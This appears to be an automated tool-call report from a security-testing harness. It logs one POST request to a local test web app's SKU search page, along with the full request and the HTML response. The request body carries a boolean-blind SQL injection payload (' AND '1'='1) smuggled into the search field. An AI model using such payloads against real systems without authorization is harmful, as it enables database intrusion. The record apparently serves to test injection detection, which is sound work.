# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: test_sqli_boolean_blind_correc
- **Call ID**: 3EyLrCLCqoI0IObhEUBar3C9M9h

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=test%27%20AND%20%271%27%3D%271
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (290 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

search=test%27%20AND%20%271%27%3D%271
[info] remote 127.0.0.1:8081 is open
[info] dns: 207ns, connect: 351.677µs, server: 20.576888ms, total: 21.709468ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:290] saved to /home/djx/yakit-projects/temp/http-request-1931845795.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-4106799128.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 02:47:38 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
